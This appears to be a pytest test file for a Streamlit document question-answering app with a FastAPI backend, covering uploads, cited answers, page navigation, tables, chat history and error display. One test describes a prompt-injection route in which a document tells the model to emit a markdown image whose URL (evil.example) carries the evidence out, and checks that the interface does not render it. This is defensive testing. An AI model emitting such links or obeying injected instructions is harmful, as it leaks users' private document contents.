from pathlib import Path

import httpx
import pytest
from fastapi.testclient import TestClient
from streamlit.testing.v1 import AppTest

from api.main import create_app
from app.models import Document, Element
from tests.test_api import upload
from tests.test_tables import make_table

UI = str(Path(__file__).parent.parent / "frontend" / "ui.py")


@pytest.fixture
def ui(settings, services, monkeypatch):
    """The real interface and API, joined without a network."""
    with TestClient(create_app(settings, services)) as client:
        requests = []

        def request(method, url, timeout=None, **options):
            requests.append((method, url, options))
            return client.request(method, url.replace("http://127.0.0.1:8000", ""), **options)

        monkeypatch.setattr(httpx, "request", request)
        app = AppTest.from_file(UI, default_timeout=20)
        app.client, app.requests = client, requests
        yield app


def texts(items):
    return " ".join(str(item.value) for item in items)


def button(app, text):
    return next(b for b in app.button if text in b.label)


def test_empty_library_shows_privacy_warning(ui):
    ui.run()
    assert not ui.exception
    assert "Google may use" in texts(ui.caption)
    assert ui.chat_input[0].disabled


def test_question_opens_highlighted_evidence(ui, make_pdf, model):
    upload(ui.client, make_pdf("Cover", "Revenue was $4,200 million."))
    ui.run()
    model.replies = [{"answer": "Revenue was $4,200 million [1].", "citations": [1]}]
    ui.chat_input[0].set_value("What was the revenue?").run()
    assert not ui.exception
    assert any("4,200" in m.value for m in ui.markdown)
    image_calls = [options["params"] for _, url, options in ui.requests if "/image" in url]
    assert image_calls and image_calls[-1]["highlight"]
    assert ui.session_state["view"]["page"] == 2


def test_citation_button_and_page_navigation(ui, make_pdf, model):
    upload(ui.client, make_pdf("Revenue one", "Other two"))
    ui.run()
    model.replies = [{"answer": "Yes [1].", "citations": [1]}]
    ui.chat_input[0].set_value("Revenue one?").run()
    button(ui, "Next").click().run()
    assert ui.session_state["view"]["page"] == 2
    button(ui, "[1]").click().run()
    assert ui.session_state["view"]["page"] == 1 and ui.session_state["view"]["highlight"]
    assert not ui.exception


def test_table_viewer(ui, services, make_pdf):
    services.parser.elements = [Element(id="t", doc_id="", type="table", page=1, caption="Table 1",
                                        table=make_table([["", "2023"], ["Revenue", "4,200"]], "million"))]
    upload(ui.client, make_pdf("a"))
    ui.run()
    button(ui, "Open").click().run()
    assert ui.dataframe[0].value.values.tolist() == [["", "2023"], ["Revenue", "4,200"]]


def test_chat_history_reloads(ui, make_pdf, model):
    upload(ui.client, make_pdf("Revenue"))
    ui.run()
    model.replies = [{"answer": "Stored answer [1]."}]
    ui.chat_input[0].set_value("Revenue?").run()
    button(ui, "New chat").click().run()
    assert "Stored answer" not in texts(ui.markdown)
    button(ui, "Revenue?").click().run()
    assert "Stored answer" in texts(ui.markdown)


def test_failed_and_processing_documents(ui, services):
    services.store.add_document(Document(id="f", name="bad.pdf", sha256="f", kind="pdf", status="failed", error="broken file"))
    services.store.add_document(Document(id="p", name="big.pdf", sha256="p", kind="pdf", status="processing", pages=200, pages_done=60))
    ui.run()
    assert not ui.exception
    assert "broken file" in texts(ui.error)


def test_unreachable_api(monkeypatch):
    def refuse(*args, **options):
        raise httpx.ConnectError("refused")

    monkeypatch.setattr(httpx, "request", refuse)
    app = AppTest.from_file(UI).run()
    assert not app.exception
    assert "not reachable" in app.error[0].value


def test_model_output_cannot_load_remote_images(ui, make_pdf, model):
    """A document could tell the model to write an image whose address leaks the evidence."""
    upload(ui.client, make_pdf("Revenue"))
    ui.run()
    leak = "![x](https://evil.example/?q=revenue)"
    model.replies = [{"answer": f"Fine [1]. {leak}", "citations": [1]}]
    ui.chat_input[0].set_value(f"Revenue? {leak}").run()
    assert not ui.exception
    shown = texts(ui.markdown) + " ".join(b.label for b in ui.button)
    assert "evil.example" in shown and "![" not in shown


def test_model_error_is_shown_once_with_the_evidence(ui, make_pdf, model):
    upload(ui.client, make_pdf("Revenue"))
    ui.run()
    model.replies = [PermissionError("401")]
    ui.chat_input[0].set_value("Revenue?").run()
    assert not ui.exception
    assert (texts(ui.markdown) + texts(ui.warning)).count("rejected the request") == 1
    assert button(ui, "[1]")
